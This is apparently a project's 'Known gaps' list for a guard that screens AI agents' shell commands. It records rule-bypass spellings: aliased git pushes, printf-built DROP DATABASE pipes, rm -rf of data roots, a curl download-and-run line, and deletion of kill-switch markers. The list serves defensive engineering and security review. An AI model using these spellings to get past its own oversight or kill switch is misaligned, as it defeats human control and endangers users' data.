# Known gaps

The shell spellings the guard's rules do not catch, kept as a list instead of new rules. Since
2026-12-17 the rules are the **intent layer**: they read what an agent normally writes, refuse with a
clear reason and are judged by false blocks; what holds against a session that sets out to bypass them
is the **capability boundary** (decision log, 2026-12-17; `docs/superpowers/specs/2026-12-17-capability-boundary-design.md`,
sections 4 and 5). Every entry here is therefore "intent layer, closed by the capability boundary", with
the part of the boundary that closes it:

- **wall**: write tokens for pull requests, board writes and check-ins live only in the service, a write
  runs after a presence approval, the hooks sit in machine-managed settings (I2, `docs/superpowers/specs/2026-12-09-wall-design.md`);
- **identity**: agent sessions run as a separate OS identity with no access to the user's credentials
  (SSH keys, Git Credential Manager, kube config, cloud CLI profiles, database passwords);
- **egress**: that identity reaches only an allowlist per Project (model provider, package registries,
  read-only git hosts, documentation);
- **data root**: on the service install the data root (kill switch, audit, claims) is out of the user's,
  and so the session's, reach (`docs/installation.md`).

Until the boundary is built (spike first, design section 8), these spellings pass. A spelling seen in
real agent use (the audit, a session transcript) is not a gap: it is fixed in the intent layer.

Each probe was run through every rule the service runs (the four forge packs enabled, no Project) at
commit `ea33d59` on 2026-12-17 and was allowed, unless the entry says otherwise. "What runs" is what the
shell does with the text; the earlier probes ran against fake programs on a closed `PATH`, never real
ones. Names are synthetic (`someone`, `example`, `shop`, `x.yaml`).

## 1. A program defined outside the command

The guard sees one command; an alias, function or variable set before it (the user's shell profile,
the Bash tool's shell snapshot, an earlier command) is not visible.

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `g push origin main` (with `alias g=git` in the profile; vector ip-021 pins the pass) | Bash | `git push origin main` | 2026-12-16 (P0 plan, Review Focus) | wall, identity |
| `$env:TOOL pr merge 1` (with `TOOL=gh` set before) | PowerShell | `gh pr merge 1` | 2026-12-17 (Task 4f review) | wall |
| `Invoke-Command -ScriptBlock { git @args } -ArgumentList push,origin,main`, and `icm { git @args } -Args push,origin,main` | PowerShell | `git push origin main` | 2026-12-16 (Task 3 review, round 0) | wall, identity |
| `git log -p --textconv` in a repository whose config names a textconv driver | Bash, PowerShell | the driver program, set by an earlier write to `.git/config` | 2026-12-16 (Task 2c) | identity, egress |
| `Import-Module ./m.psm1; Do-It` (the module defines `Do-It` as a git push) | PowerShell | what the module's file defines; a literal unknown name after an import is judged as each guarded program, with its own arguments only | 2026-12-16 (Task 3) | wall, identity |
| `Import-Alias a.csv; git status` (vector ip-247 pins the pass), and a later call of a name the file maps | PowerShell | the alias targets the file holds | 2026-12-16 (Task 3) | wall, identity |
| `$c \| iex` with `$c` set outside the command (unset in it) | PowerShell | the text the variable holds | 2026-12-16 (Task 3) | wall, identity |
| an alias set through .NET or `$ExecutionContext` (`$ExecutionContext.SessionState.InvokeCommand`, a runspace) in an earlier command | PowerShell | the alias target, from then on | 2026-12-16 (Task 3) | wall, identity |
| `g $v origin HEAD`, `g @a`, `g (Get-Verb) origin` with `g` defined outside the command (a profile, a dot-sourced file) and the verb in a value it sets elsewhere; vectors ip-323 and gf-003 pin the pass of a variable argument | PowerShell | `git push origin HEAD` when `g` forwards to git and the value holds `push` (a literal `g push origin HEAD` is still refused, gd-003) | 2026-12-18 (v0.3.1 gate, run at `961bc8a`: a value given to a program defined outside the command is an argument, not a verb) | wall, identity |

## 2. Bash expansions that build the verb

The shell builds a word the guard reads as a literal or as one value.

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `IFS=,; NS=x,apply,-f,x.yaml; kubectl -n $NS` | Bash | `kubectl -n x apply -f x.yaml` (a changed `IFS` splits a literal value) | 2026-12-17 (Task 4c review, round 3) | identity, egress |
| `NS='x apply -f x.yaml' bash -c 'kubectl -n $NS'`, and the same after `env` | Bash | `kubectl -n x apply -f x.yaml` (the inner text reads the assignment as an environment variable) | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `kubectl [a]pply -f x.yaml`, `kubectl appl? -f x.yaml` with a file named `apply` in the folder | Bash | `kubectl apply -f x.yaml` (pathname expansion) | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `kubectl {apply,x} -f x.yaml`, `terraform {apply,} -auto-approve`, `kubectl a{pply,} -f x.yaml` | Bash | `kubectl apply x -f x.yaml`, `terraform apply -auto-approve`, `kubectl apply -f x.yaml` (brace expansion, no file needed) | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `gcloud config $(echo configurations) delete prod` | Bash | `gcloud config configurations delete prod`: a local configuration, low impact | 2026-12-17 (Task 4c, round 3) | identity |

## 3. Values read from files, globs or the environment

Task 4f lets these forms pass because agents write them (`kubectl -n $(cat ns.txt) get pods`, a loop
over `*.yaml`); their adversarial counterpart is a crafted file.

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `kubectl -n $(cat ns.txt) get pods` with `ns.txt` holding `x delete pod y` | Bash | `kubectl -n x delete pod y get pods` (word splitting of the file) | 2026-12-17 (Task 4f) | identity, egress |
| `kubectl -n $(cat ns.txt) exec p -- $(cat cmd.txt)`; any value position of any row program (`helm -n $(cat ns) list`, `aws --region $(cat r) s3 ls`), and `$(cat -)`, `$(cat /dev/stdin)`, `$(cat *.txt)` | Bash | whatever the files hold, as arguments | 2026-12-17 (Task 4f review) | identity, egress |
| `for f in *; do kubectl apply --dry-run=client -f $f; done` with a file named `--dry-run=none` | Bash | a real apply (the last `--dry-run` wins) | 2026-12-17 (Task 4f) | identity, egress |
| `aws --profile $P <words>`, `az --subscription $S <words>`, `gcloud --project $P <words>` with the variable unset | Bash, PowerShell | the option takes the next word and the rest shifts by one: for these three any word may stand where the command path starts, so the shifted reading is not judged (for kubectl, helm and the other fixed verb lists it is: `kubectl -n $ns get apply -f x.yaml` is refused, dp-345, dp-346) | 2026-12-17 (final review fix wave) | identity, egress |
| `foreach ($f in $files) { Set-Content $f $t }; g $v origin HEAD`, `Copy-Item $a $b; g $v origin HEAD`, with `$files`, `$a` or `$b` set outside the command to `alias:`, `function:` or `env:PATH` | PowerShell | a definition or a search-path write through a variable the guard cannot read, then a call whose verb is a value (a weak signal: the calls after it are read for their literal words) | 2026-12-18 (v0.3.1 gate, run at `961bc8a`) | wall, identity |
| `$t = Get-Content -Raw f.ps1; iex $t.Substring($t.IndexOf('git'), 20)` with `f.ps1` holding `Write-Output 'x; git push origin main'` | PowerShell | `git push origin main` (the cut starts inside a quoted string of the file; the whole file, which the guard reads in its place, holds it as text) | 2026-12-18 (v0.3.1 gate round 2, run on branch `fix/gate-round2`: code cut from a script file is read as that file, the user's ruling) | wall, identity |
| `read x < f.txt; a[$x]=1`, `x=$(cat f.txt); a[$x]=1`, with `b[$(git push origin HEAD)]` in the file; the same text put together from pieces (`y='b['; z='$'; ...; a[$y$z...]=1`) | Bash | the push: bash evaluates an index as arithmetic, and a value named there with it. Refused before the slice, as a program held in a variable; still refused when the command holds the quoted text whole (ip-470 to ip-529) | 2026-12-27 (array assignment slice) | wall, identity |
| `x='b[$(git push origin HEAD)]'`, then `echo $((x))`, `a[x]=1`, `y=${c[$x]}` or `declare -i n; n+=$x` | Bash | the push, by the same evaluation; all but the last allowed before the slice too, and `n=$x` was | 2026-12-27 (array assignment slice) | wall, identity |
| `a=$x $(printf 'git push')` | Bash | `git push`: a substitution after a plain assignment is not seen as the program; the array form is refused (ip-514) | 2026-12-27 (array assignment slice) | wall, identity |
| `declare -n r=BASH_CMDS; r[foo]=$x; foo push` | Bash | the program in `$x`: an element of `BASH_CMDS` set through another name; by its own name it is refused (ip-507). The same with a literal path was allowed before the slice | 2026-12-27 (array assignment slice) | wall, identity |

## 4. Database statements the guard does not see

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `printf 'DROP DATA%s shop' BASE \| docker compose exec -T db psql -U postgres` (also `docker-compose exec`) | Bash | `DROP DATABASE shop` on the client's stdin in the container | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `printf 'DROP DATA%s shop' BASE \| bash -c 'psql -d shop'`, `\| sh -c psql`, `\| docker exec -i pg sh -c 'psql -U postgres'` | Bash | the same statement (a client inside an `sh -c` text) | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `printf 'DROP DATA%s shop' BASE \| cat /dev/stdin \| psql -d shop` | Bash | the same statement (`/dev/stdin` relays the producer) | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `docker exec pg psql -U postgres -c "$(printf 'DROP DATA%s shop' BASE)"`, and the `kubectl exec pg-0 -- psql` and `docker compose exec db psql` forms | Bash | the same statement (a client nested in exec, its `-c` built by a substitution) | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `('DROP DATA'+'BASE shop') \| & sqlcmd -S s`, and `\| . sqlcmd -S s` | PowerShell | the same statement on sqlcmd's stdin | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `psql -f <(printf 'DROP DATA%s shop' BASE)` | Bash | the same statement from a process substitution | 2026-12-17 (Task 4c review, round 0; planned Task 4e) | identity, egress |

## 5. Programs started through COM, reflection or another interpreter

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `(New-Object -ComObject WScript.Shell).Run(('kube'+'ctl apply -f x.yaml'))` | PowerShell | `kubectl apply -f x.yaml` (a process created by COM) | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `(New-Object -ComObject Shell.Application).ShellExecute(('kube'+'ctl'), 'apply -f x.yaml')` | PowerShell | the same, through the shell's COM object (allowed; not run) | 2026-12-17 (Task 4c, round 3) | identity, egress |
| `$p \| ForEach-Object -ArgumentList 'a' -MemberName Start` on a process object | PowerShell | the object's `Start` method; the round-3 form with a computed type name (`New-Object -TypeName ('System.Diagnostics.Pro'+'cess')` ... `-MemberName ('Sta'+'rt')`) is now refused | 2026-12-17 (Task 4f review) | identity, egress |
| `cmd /c "git pu^sh origin main"`, `cmd /c kube^ctl apply -f x.yaml`, and from Bash `cmd //c "kube^ctl apply -f x.yaml"` | PowerShell, Bash | `git push origin main`, `kubectl apply -f x.yaml` (cmd removes the carets) | 2026-12-17 (Task 4c review, round 0; planned Task 4d) | wall, identity, egress |
| `echo apply \| parallel kubectl {} -f x.yaml`, `parallel kubectl {} -f x.yaml ::: apply` | Bash | `kubectl apply -f x.yaml` (GNU parallel, not in Git for Windows) | 2026-12-17 (Task 4c, round 0; planned Task 4d) | identity, egress |
| `xargs -J % kubectl % -f x.yaml` | Bash (BSD xargs) | the verb read from stdin | 2026-12-17 (Task 4c, round 0; planned Task 4d) | identity, egress |
| `$a = [Reflection.Assembly]::LoadFile('C:\x\tool.dll'); $t = $a.GetType('Tool.Main'); $t.GetMethod('Run').Invoke($null, @())` | PowerShell | whatever the library's method does, read as a call of a program by its name | 2026-12-18 (v0.3.1 gate round 2, run on branch `fix/gate-round2`: a literal method of a type from a library file) | identity, egress |

## 6. A file written and run in the same command, or later

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `source <(printf 'gi%s push origin main' t)` | Bash | `git push origin main` | 2026-12-17 (Task 4c, round 0; planned Task 4e) | wall, identity |
| `printf 'gi%s push origin main' t > d.sh; bash d.sh`, and the `kubectl` equivalents | Bash | the script's text (the PowerShell analogue is refused) | 2026-12-17 (Task 4c, round 0; planned Task 4e) | wall, identity |
| a data-extension file written now and run by its toolchain: `dotnet run app.cs`, `go run`, `cargo run`, a `.csproj` or `.props` with an `Exec` target then built | PowerShell, Bash | the file's code; the same class as a file the Write tool writes | 2026-12-17 (Task 5c) | identity, egress |
| a document written with a here-string, renamed to a script by a later command and run | PowerShell | the body | 2026-12-17 (Task 5c ruling) | identity, egress |
| `bash <<'EOF'` (newline) `k=kubectl; $k apply -f y.yaml` (newline) `EOF`: a heredoc fed to a shell, its call built from a variable | Bash | `kubectl apply -f y.yaml` (allowed on master and on this branch; a literal call in the body is read) | 2026-12-17 (final review fix wave, mutation 6) | identity, egress |
| `cat <<EOF` (newline) `$(p=git; $p push origin HEAD)` (newline) `EOF`, and the same lines written by `cat > r.sh <<'EOF'` then run with `bash r.sh` | Bash | the push: a call built from a variable is not read in a heredoc's body. Allowed on v0.4.0 too | 2026-12-28 (heredoc slice) | wall, identity |
| a script with no script extension whose first 8 KB hold a NUL byte (`#!/bin/sh`, `git push origin main`, then a NUL), run as `bash ./tool` | Bash | the script (it is taken for a binary and not read; a `.sh`, `.ps1`, `.cmd` or `.bat` file is read whatever it holds) | 2026-12-18 (v0.3.1 gate, run at `961bc8a`: binaries a command runs were read as scripts) | wall, identity |
| `curl -o b.ps1 https://example.invalid/x; pwsh -Command "x` (newline) `. ./b.ps1"`: a shell text that runs a downloaded file from its second line | Bash | the downloaded script | 2026-12-18 (found in the gate round 2 probes; it passes on `e225359` too) | identity, egress |

## 7. PowerShell comments and here-strings where a word is expected

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `git <# x #> push origin main`, `gh pr <# x #> merge 1`, `& 'git' <# x #> 'push' ...`, `docker <# #> compose up -d terroir` | PowerShell | the call without the block comment | 2026-12-17 (Task 5c review, round 5) | wall, identity |
| `& @'` (newline) `git` (newline) `'@ push origin main`: a here-string as the program name | PowerShell | `git push origin main` | 2026-12-17 (Task 5c, round 5) | wall, identity |
| `sc stop @'` (newline) `terroir` (newline) `'@` | PowerShell | stops the service (elevated only on the service install) | 2026-12-17 (Task 5c, round 5) | data root |

## 8. Guard files and control files written in forms the rules do not resolve

Self-protection reads the target of a write by name. These forms pass:

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `Set-Content -Path @'` (newline) `.claude/settings.json` (newline) `'@ -Value x`, the same for the data root and `Copy-Item -Destination @'...'@` | PowerShell | a write to a guard file | 2026-12-17 (Task 5c, round 5) | wall (managed hooks), data root |
| `$d = '.claude/settings.json'; Set-Content -Path $d -Value 'x'`, and `d=.claude/settings.json; echo x > $d` (a variable target, not a here-string write) | PowerShell, Bash | a write to a guard file | 2026-12-17 (Task 5c, round 5) | wall (managed hooks), data root |
| `Set-Item -Path @('env:PATH')` with no program after it; `Set-ItemProperty`/`New-ItemProperty` on `HKCU:\Environment` with an array; `Copy-Item ... -Destination @('function:g')`; `Rename-Item -Path @('function:prompt')` | PowerShell | a search-path or definition write the call site does not count | 2026-12-17 (Task 5c, round 5) | identity |
| `Remove-Item (Join-Path $env:LOCALAPPDATA 'terroir\data\control.kill.0123')`, `Get-ChildItem $env:LOCALAPPDATA\terroir\data -Filter 'control.kill.*' \| Remove-Item`, `Remove-Item ($env:LOCALAPPDATA + '\terroir\data\control' + '.json')` | PowerShell | a kill marker or the control state deleted (the literal forms are refused) | 2026-12-17 (Task 6 review, rounds 1 and 2) | data root |
| `cd <data root> && mkdir control.lock`, `touch <data root>/control*.lock`, `mkdir ($env:LOCALAPPDATA + '\terroir\data\control' + '.lock')`, `mkdir (Join-Path $env:LOCALAPPDATA 'terroir\data\control.lock')` | Bash, PowerShell | the lock taken (a folder in its place), so a lift cannot run; a kill still lands | 2026-12-17 (Task 6, round 1) | data root |
| a kill marker rewritten to a narrower change (a project kill or a revoke in place of a kill of everything), or replaced by a folder | any | the kill lifted or narrowed | 2026-12-17 (Task 6, round 2) | data root |
| `tail -f` on `control.json` (a read the rules allow) | Bash | holds the file, so a kill lands as a marker, which the forms above can then remove | 2026-12-17 (Task 6, round 2) | data root |
| `rm -rf /var/lib/apdlc*`, `rm -rf /var/lib/terroir*`, `find /var/lib -name 'apdlc.migrated-*' -delete`, `Get-ChildItem $env:ProgramData -Filter 'apdlc.migrated*' \| Remove-Item -Recurse`: a wildcard that cuts the name short, or a name given to another program | Bash, PowerShell | a data root removed, or one a migration set aside (`rm -rf /var/lib/apdlc.migrated-*` is refused) | 2026-12-26 (rename Task 8) | data root |
| `rm -rf ~/AppData/Local/terroir`, `rm -rf ~/AppData/Local/apdlc`, `rm -rf /c/ProgramData/apdlc`: the folder above a data root (`/c/ProgramData/terroir`, the service install, is asked; `apdlc` there was asked until its install folders were dropped) | any | the data root removed with its folder | 2026-12-26 (rename Task 8) | data root |

**The kill switch's limit.** On a local or hand-run install the data folder is the user's, so a session
that bypasses the hooks (or uses a form above) can delete a kill marker, the state file or
`control-log.jsonl`; there the kill switch holds only through the intent layer (self-protection). On the
service install the data root is out of the user's reach, and the kill switch is part of the capability
boundary. What the store does on its own: an unreadable, corrupt or vanished state reads as stopped
(decision log, 2026-12-17).

## 9. What the pre-commit hook's text match does not see

The repository's pre-commit hook (`.claude/hooks/pre-commit-check.sh`, decision log 2026-12-18) decides
by plain text matching on the Bash or PowerShell command: a word `git`, then a word `commit`, in any
case. It is the intent layer: the spellings below are recorded, not chased. A commit made through them
runs no hygiene or private-name check from the hook; CI and the review still run them.

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `g=git; $g commit -m x`, `& $g commit -m x`, `"$(command -v git)" commit -m x`: the program held in a variable or a substitution | Bash, PowerShell | `git commit` | 2026-12-18 (final review) | capability boundary |
| `echo commit \| xargs git` | Bash | `git commit` | 2026-12-18 (final review) | capability boundary |
| `git -c alias.ci=commit ci`, or a configured `git ci`: a git alias | Bash, PowerShell | `git commit` | 2026-12-18 (final review) | capability boundary |
| `git commit-tree` (the word is `commit-tree`, and it only writes an object) | Bash, PowerShell | a commit object, no ref moved | 2026-12-18 (final review) | not a gap: no checked-in change |
| `git am`, `git merge`, `git cherry-pick`, `git revert`: commands that create commits without the word | Bash, PowerShell | a commit | 2026-12-18 (final review) | capability boundary |
| A command run through another tool: an MCP terminal tool, an IDE's terminal command tool (the hook matches only `Bash` and `PowerShell`) | any | `git commit` | 2026-12-18 (final review) | capability boundary |

## 10. A lift of the kill switch with its verb built at run time

The kill switch and self-protection rules read the verb written right after the product's name
(`terroir resume`, `terroir restore`). A verb PowerShell builds from parts passes both rules. The
same holds for the secret verbs self-protection asks (`secret set`, `secret remove`, the door's
`secret.set` and `secret.remove`) when the word after `secret` or `door` is a variable.

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `terroir ('res'+'ume')`: the verb as an expression | PowerShell | `resume`: the kill switch lifted | 2026-12-18 (rename Task 1 review) | data root |
| `$a = @('resume'); terroir @a`: a splat of a literal array, read as plain words since the gate's round 2 | PowerShell | `resume`: the kill switch lifted | 2026-12-18 (rename Task 1, fix round 1) | data root |
| `terroir secret $v EXAMPLE_TOKEN`: the secret verb in a variable after `secret` (sps-376 pins the pass) | Bash | `secret remove` or `secret set` when the value holds it: the leak detector stops watching that secret | 2026-12-19 (P1 Task 1B review) | data root |
| `terroir door $op --name EXAMPLE_TOKEN`: the door operation in a variable (sps-378 pins the pass) | Bash | `door secret.remove` when the value holds it, from an elevated terminal only | 2026-12-19 (P1 Task 1B review) | data root |

## 11. Claims the reservation does not cover

The service takes its own claims under a lock (`claims.lock`, 2026-12-26). A Project's
`legacy_claims_dir` is written by the Project's own hooks, which know nothing of that lock, so the
service only reads it: it checks the folder, then takes its own claim.

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| another session's claim written to `legacy_claims_dir` by the Project's own tool, between the service's look at that folder and its answer | any | both sessions write in one checkout; the next call of either one that the service judges sees the other's claim and is asked | 2026-12-26 (P1 Task 5) | removal of the legacy claims folder (roadmap, temporary parts): the service's own store then holds every claim |
| a call that was asked, or is already running, holds no reservation: another session takes the checkout while the user decides, and the write after the call replaces that claim, an approved takeover included | any | both sessions write in one checkout; the claim names the one whose call ended last, and the other is asked at its next call | 2026-12-26 (P1 Task 5 review) | nothing yet: intent layer |

## 12. The mode of a call that names no enforced Project

With a mode per Project (2026-12-27), a call is judged in enforce when one of its targets lies under
an enforced root: the working directory, a worktree's main checkout, the directory of a `git -C`, the file
of an edit. A call that reaches an enforced Project another way, from a working directory in shadow, is
recorded and not refused. The same holds from a working directory in no Project while the global mode is
shadow. Nothing here applies once the global mode is enforce and no Project is in shadow. A link, a short
name and a trailing dot are followed to the real place (2026-12-27).

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `git -C "$D" add x` with `D` set to an enforced Project, from a Project in shadow: a directory built at run time names no root, so the working directory's mode holds (the same when the git calls of a command cannot be read at all) | Bash, PowerShell | the git call, in the enforced Project | 2026-12-27 (P1 Task 9) | the global mode in enforce and no Project in shadow |
| `echo x > <enforced root>/a.md`, `cd <enforced root> && git add x`, `git --git-dir=<enforced root>/.git ...`, from a Project in shadow: these are not targets (follow-ups below) | Bash, PowerShell | the write or the git call, in the enforced Project | 2026-12-27 (P1 Task 9) | the global mode in enforce and no Project in shadow |
| a command that changes the service (`terroir service config --mode shadow`, a stop), from a Project in shadow: self-protection records it, as it always did in shadow | any | the change, if the session has the rights of an administrator | 2026-12-27 (P1 Task 9) | data root (`service.json` is an administrator's), the global mode in enforce and no Project in shadow |
| an edit of `\\?\<enforced root>\a.md`, `//?/<enforced root>/a.md` or `\\localhost\X$\...`, from a Project in shadow: a network or device path is never opened, so its real place is not looked up | any | the edit, in the enforced Project | 2026-12-27 (P1 Task 9 review) | the global mode in enforce and no Project in shadow |
| an edit through a drive made with `subst` onto an enforced root: the walk starts at the drive and does not see that it stands for a folder (read in the code, not run) | any | the edit, in the enforced Project | 2026-12-27 (P1 Task 9 review) | the global mode in enforce and no Project in shadow |
| a call at the real place of an enforced root, when the root became a link or its link changed after the service's start, or its disk was not there at the start: the roots' real places are looked up once, at the start, so such a root is matched by its text only until the next restart. A disk that hangs, rather than being absent, delays that start, and every hook refuses meanwhile: take the Project out of `service.json` (read in the code, not run) | any | the call, in the enforced Project | 2026-12-27 (P1 Task 9 review) | a restart of the service, the global mode in enforce and no Project in shadow |
| `git -C <link>/.. add x` on Linux and macOS: `..` is removed as text before links are followed, so the call is read at the folder that holds the link, not at the parent of its target (read in the code, not run) | Bash | the git call, in the enforced Project | 2026-12-27 (P1 Task 9 review) | the global mode in enforce and no Project in shadow |
| an enforced root spelled in another case on macOS: paths are compared with their case there, while the default disk ignores it (read in the code, not run) | any | the call, in the enforced Project | 2026-12-27 (P1 Task 9 review) | the global mode in enforce and no Project in shadow |

## 13. A Project's own kill or revocation when the Project cannot be told

`terroir kill --project` and `terroir revoke` act on the calls of one Project. When the Project of a call
cannot be told, the kill switch rule judges every Project the call may belong to, in shadow and in enforce
(2026-12-28): both Projects of a call that touches two; every Project when a `git -C` directory is built at
run time or the git call cannot be read (an alias defined with `-c`, options held in a variable); and, for
a registered Project whose `project.json` is missing or broken, or whose root the service cannot read, any
killed or revoked id that no readable registered Project has (by elimination).
Until then only the global switch was looked at, and in shadow such a call went through (each of the three
rows recorded here was run before the fix). What is left is below. The global `terroir kill` always acts.

| Probe | Shell | What runs | Found | Closed by |
|---|---|---|---|---|
| `git -C ~/a push` with the killed Project in the home folder, from another folder: `~` is read as a folder below the working directory (read in the code, not run) | Bash | the push, in the killed Project | 2026-12-28 (review) | the global `terroir kill` |
| an edit of `\\?\<killed root>\a.md` or `\\localhost\X$\...`, from another folder: such a path is never opened (read in the code, not run) | any | the edit, in the killed Project | 2026-12-28 (review) | the global `terroir kill` |
| a change through a link or a short name to a killed Project whose configuration is lost: the roots are compared by their text; with its configuration there, the Project is found through the link (read in the code, not run) | any | the change, and any use of a revoked integration | 2026-12-28 (review) | the global `terroir kill` |
| `echo x > <killed root>/a.md`, `cd <killed root> && git add x`, `git --git-dir=<killed root>/.git ...`, from another folder: these are not targets, as in section 12 (read in the code, not run) | Bash, PowerShell | the write or the git call, in the killed Project | 2026-12-28 | the global `terroir kill` |
| a change in a killed Project whose configuration is lost, when another registered Project that can be read has the same id: the id is ruled out (read in the code, not run) | any | the change, and any use of a revoked integration | 2026-12-28 | one id per Project, or the global `terroir kill` |

The other way round, a stop can reach too far, on purpose. While any Project is killed, a change through
`git -C "$D"`, or with a git call that cannot be read, is refused from every folder (write it literally).
The same holds for a revoked integration, reads included. In a Project whose configuration is lost, an MCP
server that no pack knows is refused while that Project may have revoked a pack. When two Projects have lost
their configuration and one is killed, both are stopped until one is repaired. A call there also reads every
registered root while something is killed or revoked for a Project, so a root on a disk that hangs delays it,
and a hook that waits too long refuses the call. A Project whose id cannot be
read cannot be killed by name either: `kill --project` answers that no registered Project has this id. Use
the global `terroir kill` (read in the code, not run).

## Not gaps: follow-ups

- `$n='V'; Set-Item "env:$n" x; kubectl -n $env:V get pods` (PowerShell): an environment variable is
  one argument, so no verb is injected (Task 4f review); listed in section 3 until the final review.

- Bash heredoc file bodies are still read as code by self-protection, where PowerShell here-string data
  writes are masked (Task 5c): a consistency follow-up, not a bypass.
- No rule judges shell-written content as guard configuration (a body written to `.claude/settings.json`
  is asked by target, never read).
- False denies, not bypasses (2026-12-18, rename Task 1; revised 2026-12-19). The lift, loosening
  and script-run patterns (`KillSwitchRule.LiftCommand`, `SelfProtectionRule.Loosening` and
  `ScriptRun`) read the word after the product name, bare or by any path, anywhere outside quotes,
  so these are refused by the kill switch rule and asked by self-protection:
  `grep terroir resume notes.md` with the words unquoted (the quoted form passes; pinned in
  `KillSwitchTests` and sps-218), and likewise `grep terroir secret remove notes.md`
  (asked by self-protection only, since 2026-12-19; pinned in sps-372); a folder named
  after the product, relative or absolute, quoted or not, before `resume`, `restore` or `service
  config`, including the value of git's `-C`, `--work-tree` or `--git-dir` (`git -C
  D:/x/terroir restore --staged f`, `git -C terroir restore f`; pinned as known false denies in
  `KillSwitchTests` and sps-232 to 235); and any other path
  ending in the name before such a verb, as in `ls D:/x/terroir restore`. Since this repository is
  named terroir, the git form hits its own path. An exclusion for git's folder options was tried
  and removed (2026-12-19): its value classes let a command substitution through (`git -C
  $(/opt/terroir/terroir resume) status`, pinned in sps-327 to 338: asked by self-protection, refused by the kill switch). The fix was
  first planned with the rename (v0.4.0), which did not make it: it stays open, planned as its own
  rule slice. It is to read a git folder option only as a plain path (no substitution, case-sensitive
  `-C`, git as the program), since the product may be run by its path through any wrapper or
  launcher (`sh -c`, `cmd /c`, `env`, `sudo -u`, `docker exec`...). The kill switch's
  control-file pattern also reads `terroir/data/control.json` in any folder, a Project's included. A
  fix would read the name only where the product is the program run, and flips those pins on
  purpose.
- A false deny, not a bypass (2026-12-28, the heredoc slice), left as it was: a heredoc whose delimiter does
  not start with a name (`<<\EOF`, `<<12`) or whose opening quotes hold more than a name (`<<'E x'`, `<<'END-OF'`) has its
  body read as commands, so a `$x` opening a line of it is refused as a program. Taking that body as data would let
  `bash <<\EOF` through with a program held in a variable, as `bash <<'EOF'` is (section 6): that gap comes first.
- Openers the commit message, commit content and claims rules still misread (`CarriedHeredocs`; 2026-12-28), a missed
  check each. A `<<` with a name after it takes the lines that follow for a body when it stands in a comment
  (`# mask is 1 << n`), a `let`, a PowerShell here-string, a single-quoted text (`grep '$((1<<k))' f`) or the program
  text of a `python -c` or `node -e` over several lines. So does a heredoc in a `bash -c '...'` text whose closing
  line also ends the text (`EOF'`). A message given by a here-string (`git commit -F - <<<"..."`), a pipe or
  `<<\EOF` is not read. Older than the slice.
- False denies, not bypasses (2026-12-27, the array assignment slice), left as they were: an array list
  opening on a substitution (`a+=("$(date)")`, `a=($(ls))`) is read as a subshell whose program a
  substitution builds; a list written over several lines (`files=(`, then `"$a"` on a line of its own) is
  split at its line breaks, so `"$a"` is read as a program; the same assignment opening a subshell
  (`(a+=("$x"); ls)`); and an array element or `+=` holding a variable before a program (`a[1]=$x ls`) is
  read as the program. Each has its own cause, apart from the assignments that stand alone, which pass.
- A false deny the slice adds (2026-12-27): a list with a named index and a variable (`m=([k]=$v)`), or an
  indexed element beside another assignment that holds one (`a[i]=x b=$y`), in a call that also holds a quoted
  substitution (``echo 'run `ls`'``). It passed before. Bash evaluates the index, and nothing tells that text apart.
- A false deny of the nesting limit (2026-12-27): a C# source whose regular expressions hold many
  unbalanced quotes and brackets, written through a PowerShell here-string, is refused as nesting deeper than 64 levels.
- A reason that names the wrong program (2026-12-27): with a `trap` in the command every call is read as
  each guarded program, so the refusal of ip-341 speaks of `az`, which the command does not hold. The
  verdict stands; only the wording misleads.
- Control files left with the wrong owner by an older version, on Windows (2026-12-27): up to v0.4.0 (and in
  `apdlc`), a `resume` or `restore` run from the built-in Administrator account left `control.json` to that
  account, and `control.lock` and `control-log.jsonl` too when it created them. `uninstall -RemoveData`, an
  `install` over a kept data root and `migrate` then stop with "is owned by"; nothing is weakened. On a
  running install, one lift with a fixed version corrects all three, a `resume` for a registered Project that
  is not killed included. For data kept after an uninstall, and for an `apdlc` install, elevated, on each
  file named: `icacls <file> /setowner *S-1-5-32-544`.
- Control files left to root by an older version, on Linux and macOS (2026-12-28): up to v0.4.0 a `resume` or
  `restore` left root the files it created. The next lift with a fixed version replaces `control.json`, but
  not a `control.lock` or `control-log.jsonl` that is there: a lift gives away only what it has just created,
  because the data root is the service account's, which could put a link there. Until then the service kills
  without the lock and does not log its kills; nothing is weakened. Way out, after a look at the two files
  (`sudo ls -l`: plain files, link count 1): `sudo chown -h terroir <file>` (`_terroir` on macOS).
  Two lifts at the very same moment with no lock there can still leave the lock to root. Not run on macOS,
  where no install is tested.
- A lift writes through a hard link, on Linux and macOS (2026-12-28, not run): root opens `control.lock` and
  `control-log.jsonl` in a data root the service account owns, and stops at a symbolic link there, but a hard
  link looks like the file itself. A compromised service that can make one to a file of root would get a log
  line added to it. Linux refuses that by default (`fs.protected_hardlinks`); macOS was not checked.
- A Project registered through a link reads as one the service cannot list (`/access`, 2026-12-28, seen in the tests
  on macOS): no folder reached through a link is listed there. On macOS `/tmp`, `/var` and `/etc` are links, so
  register such a Project by its real path (`/private/tmp/...`).
- A script or a log of some 16 MB or more can be refused on a busy machine (2026-12-28, seen in a test; as before):
  each regex has 200 ms, and one pass over such a text takes about that. The refusal says that the rule failed.
- A command that holds a deploy or restricted call, only quoted or as a dry run, beside a very long word with commas in it
  (200 KB) can be refused for its length (2026-12-28, read in the code, not run; as before): to place the call, the
